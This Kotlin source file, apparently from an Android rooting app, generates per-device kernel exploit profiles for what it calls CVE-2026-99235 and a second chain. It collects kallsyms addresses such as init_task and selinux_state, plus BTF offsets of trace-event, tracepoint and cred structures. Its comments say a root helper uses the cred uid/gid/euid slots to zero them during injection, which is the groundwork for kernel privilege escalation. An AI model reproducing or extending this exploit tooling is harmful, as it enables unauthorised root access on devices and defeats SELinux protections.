package com.extractkit.app

import android.content.Context

/**
 * 9.538：统一锻造器 —— 标定一次，参数适配所有链路。
 *
 * 标定成功后 [EkSymsStore] 已把本机 kallsyms 全表落盘。本对象从那份表按需现场
 * 生成各链路 profile，表外内核不再一刀切拒跑：
 *   - 99235：7 个链接来自本机 kallsyms；57 个必需结构值来自标定导入镜像的 BTF（47 个布局成员 + 9 个 cred 身份槽 + tpf_stride），
 *            加上 payload 内固定的 cred 槽 0x400，共 58 个必需结构键一起落盘（fef_len 可选，旧内核无 len 成员时省略）。
 *            不再按 KMI 或 g142 默认布局跨内核硬套；引擎的每个字段访问都读这张表。
 *   - 53361：代理 [Ek53361Gen]（结构偏移按 KMI + 5 个符号锚点）。
 *
 * 所有输出 release 写成本机全串，与 profile.rs 的 validate_release 严格校验一致。
 */
internal object EkProfileForge {

    /** 99235 的 7 键顺序，必须与 profile.rs 一致。 */
    private val KEYS_99235 = listOf(
        "trace_event_reg", "global_trace", "named_triggers", "trigger_hist_cmd",
        "init_task", "ok_to_free_tracepoints", "selinux_state",
    )

    private val HEX_RE = Regex("^0x[0-9a-f]+$")

    /** 99235 引擎的非 cred 身份 BTF 字段（47 个）：profile 键、BTF 类型、成员名。 */
    private val FIELDS_99235 = listOf(
        Triple("task_cred", "task_struct", "cred"),
        Triple("task_real_cred", "task_struct", "real_cred"),
        Triple("task_tasks", "task_struct", "tasks"),
        Triple("task_pid", "task_struct", "pid"),
        Triple("cred_security", "cred", "security"),
        Triple("cred_user", "cred", "user"),
        Triple("cred_user_ns", "cred", "user_ns"),
        Triple("cred_ucounts", "cred", "ucounts"),
        Triple("cred_group", "cred", "group_info"),
        Triple("cred_cap_inh", "cred", "cap_inheritable"),
        Triple("cred_cap_perm", "cred", "cap_permitted"),
        Triple("cred_cap_eff", "cred", "cap_effective"),
        Triple("cred_cap_bset", "cred", "cap_bset"),
        Triple("cred_cap_amb", "cred", "cap_ambient"),
        Triple("tef_call", "trace_event_file", "event_call"),
        Triple("tef_tr", "trace_event_file", "tr"),
        Triple("tef_triggers", "trace_event_file", "triggers"),
        Triple("evd_list", "event_trigger_data", "list"),
        Triple("evd_priv", "event_trigger_data", "private_data"),
        Triple("evd_cmdops", "event_trigger_data", "cmd_ops"),
        Triple("evd_named", "event_trigger_data", "named_list"),
        Triple("evd_name", "event_trigger_data", "name"),
        Triple("htd_file", "hist_trigger_data", "event_file"),
        Triple("tec_class", "trace_event_call", "class"),
        Triple("tclass_system", "trace_event_class", "system"),
        Triple("tef_flags", "trace_event_file", "flags"),
        Triple("tef_sm_ref", "trace_event_file", "sm_ref"),
        Triple("tef_tm_ref", "trace_event_file", "tm_ref"),
        Triple("tec_tp", "trace_event_call", "tp"),
        Triple("tec_flags", "trace_event_call", "flags"),
        Triple("tclass_probe", "trace_event_class", "probe"),
        Triple("tclass_reg", "trace_event_class", "reg"),
        Triple("tclass_fields", "trace_event_class", "fields"),
        Triple("fef_link", "ftrace_event_field", "link"),
        Triple("fef_name", "ftrace_event_field", "name"),
        Triple("fef_type", "ftrace_event_field", "type"),
        Triple("fef_filter_type", "ftrace_event_field", "filter_type"),
        Triple("fef_offset", "ftrace_event_field", "offset"),
        Triple("fef_size", "ftrace_event_field", "size"),
        Triple("fef_is_signed", "ftrace_event_field", "is_signed"),
        Triple("tp_name", "tracepoint", "name"),
        Triple("tp_static_call_key", "tracepoint", "static_call_key"),
        Triple("tp_iterator", "tracepoint", "iterator"),
        Triple("tp_funcs", "tracepoint", "funcs"),
        Triple("tpf_func", "tracepoint_func", "func"),
        Triple("tpf_data", "tracepoint_func", "data"),
        Triple("tpf_prio", "tracepoint_func", "prio"),
    )

    /** cred 身份槽位（9 个）：98260 注入时按这组字段改写清零窗口；随 99235 profile 一并落盘，不改 99235 的 7 个链接键。 */
    internal val CRED_ID_FIELDS = listOf(
        "usage", "uid", "gid", "suid", "sgid", "euid", "egid", "fsuid", "fsgid",
    )

    /** 47 个布局成员 + 9 个 cred 身份槽 + 按 sizeof 计算的 tpf_stride + cred_off（payload 固定槽）= 58 键。fef_len 另按存在性可选。 */
    internal val KEYS_99235_STRUCT: List<String> =
        FIELDS_99235.map { it.first } + CRED_ID_FIELDS.map { "cred_$it" } + "tpf_stride" + "cred_off"

    private fun asset(ctx: Context, name: String): ByteArray? =
        runCatching { ctx.assets.open(name).use { it.readBytes() } }.getOrNull()

    private fun hex(v: Long): String = "0x" + java.lang.Long.toHexString(v)

    /** 兼容 NAME 0xADDR / ADDR TYPE NAME / ADDR NAME 三种表格式。 */
    private fun parseSyms(text: String): Map<String, Long> {
        val out = HashMap<String, Long>(4096)
        for (raw in text.lineSequence()) {
            val line = raw.trim()
            if (line.isEmpty() || line.startsWith("#")) continue
            val t = line.split(' ', '\t').filter { it.isNotEmpty() }
            when {
                t.size >= 3 && t[0].startsWith("0x") -> put(out, t[2], t[0])
                t.size >= 3 && !t[0].startsWith("0x") && t[1].startsWith("0x") -> put(out, t[0], t[1])
                t.size == 2 && t[1].startsWith("0x") -> put(out, t[0], t[1])
                t.size >= 3 && !t[0].startsWith("0x") && !t[1].startsWith("0x") -> put(out, t[2], t[0])
            }
        }
        return out
    }

    private fun put(m: MutableMap<String, Long>, name: String, hexAddr: String) {
        if (m.containsKey(name)) return
        // 9.538: 内核地址 fffffffc... 超过 Long.MAX_VALUE，toLongOrNull(16) 会溢出返回 null；
        // 用 BigInteger.longValue() 取低 64 位补码，Long.toHexString() 能原样还原。
        val h = hexAddr.removePrefix("0x").removePrefix("0X")
        val v: Long = try {
            java.math.BigInteger(h, 16).toLong()
        } catch (_: Throwable) {
            return
        }
        if (v == 0L) return
        m[name] = v
    }

    private fun symsOf(syms: ByteArray): Map<String, Long>? =
        runCatching { parseSyms(String(syms, Charsets.UTF_8)) }.getOrNull()

    // ---------- 99235：7 链接 + 58 结构键（+ 可选 fef_len），全部来自本机标定 ----------

    /** 从本机标定 BTF 提取布局；任一字段缺失返回 null，不悄悄回退旧内核默认值。 */
    fun structure99235(btf: Btf): Map<String, String>? {
        val out = LinkedHashMap<String, String>(KEYS_99235_STRUCT.size)
        for ((key, struct, member) in FIELDS_99235) {
            val off = btf.memberOffset(struct, member) ?: return null
            if (off < 0) return null
            out[key] = hex(off.toLong())
        }
        // 98260 的 root helper 按这组字段改写清零窗口；标定一次即随 BTF 落盘。
        for (member in CRED_ID_FIELDS) {
            val off = btf.memberOffset("cred", member) ?: return null
            if (off < 0) return null
            out["cred_$member"] = hex(off.toLong())
        }
        val tpFuncSize = btf.sizeOf("tracepoint_func") ?: return null
        if (tpFuncSize <= 0) return null
        out["tpf_stride"] = hex(tpFuncSize.toLong())
        // 5.15.194/197 没有 len 成员：省略键即零初始化语义，不能伪造偏移。
        btf.memberOffset("ftrace_event_field", "len")?.let { off ->
            if (off >= 0) out["fef_len"] = hex(off.toLong())
        }
        out["cred_off"] = hex(0x400L)
        return if (KEYS_99235_STRUCT.all { out[it]?.matches(HEX_RE) == true }) out else null
    }

    /** 纯函数版，便于单测拿 full ksg + 布局直接核对。 */
    fun forge99235Text(kernel: String, syms: ByteArray, structures: Map<String, String>? = null): String? {
        val s = symsOf(syms) ?: return null
        val vals = ArrayList<String>(KEYS_99235.size)
        for (k in KEYS_99235) {
            val v = s[k] ?: return null
            vals.add(hex(v))
        }
        val layout = structures ?: return null
        for (k in KEYS_99235_STRUCT) {
            if (layout[k]?.matches(HEX_RE) != true) return null
        }
        val optionalLen = layout["fef_len"]
        if (optionalLen != null && !optionalLen.matches(HEX_RE)) return null
        val tok = Ek99235Table.tokenOf(kernel) ?: "local"
        val sb = StringBuilder(560)
        sb.append("# CVE-2026-99235 link + structure profile\n")
        sb.append("# generated by EkProfileForge from local calibration: kallsyms 7/7 + BTF 57/57 + cred slot\n")
        sb.append("release=").append(kernel).append('\n')
        sb.append("token=").append(tok).append('\n')
        for (i in KEYS_99235.indices) {
            sb.append(KEYS_99235[i]).append('=').append(vals[i]).append('\n')
        }
        for (k in KEYS_99235_STRUCT) {
            sb.append(k).append('=').append(layout[k]).append('\n')
        }
        if (optionalLen != null) sb.append("fef_len=").append(optionalLen).append('\n')
        return sb.toString()
    }

    fun forge99235(ctx: Context, kernel: String, syms: ByteArray): String? =
        forge99235Text(kernel, syms, EkSymsStore.structureFor(ctx, kernel))


    // ---------- 53361：代理 ----------

    fun forge53361(ctx: Context, kernel: String, kmi: String, syms: ByteArray): String? =
        Ek53361Gen.build(ctx, kernel, kmi, syms)
}
